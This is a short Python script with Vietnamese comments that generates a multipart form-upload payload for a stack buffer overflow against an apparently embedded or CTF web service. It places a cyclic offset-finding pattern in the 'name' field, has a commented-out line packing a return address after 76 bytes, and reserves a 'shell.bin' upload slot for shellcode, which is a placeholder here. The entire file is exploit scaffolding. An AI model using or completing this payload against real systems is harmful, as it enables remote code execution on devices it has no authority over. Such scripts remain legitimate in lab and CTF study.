# gen_raw.py
import struct

BASE = 0x411740
# Dùng chuỗi cyclic để tìm offset nếu chưa biết
# payload_name = b"aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaab"
# payload_name = b"A" * 76 + struct.pack(">I", BASE) # Giả sử offset là 76
payload_name = b"aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa"

boundary = b"exploit"
# Cấu trúc này mô phỏng đúng cách browser gửi multipart
data = b"--" + boundary + b"\r\n"
data += b'Content-Disposition: form-data; name="name"\r\n\r\n'
data += payload_name + b"\r\n"
data += b"--" + boundary + b"\r\n"
data += b'Content-Disposition: form-data; name="id_photo"; filename="shell.bin"\r\n'
data += b"Content-Type: application/octet-stream\r\n\r\n"
data += b"SHELLCODE_HERE_MAX_1MB" + b"\r\n"
data += b"--" + boundary + b"--\r\n"

with open("payload.bin", "wb") as f:
    f.write(data)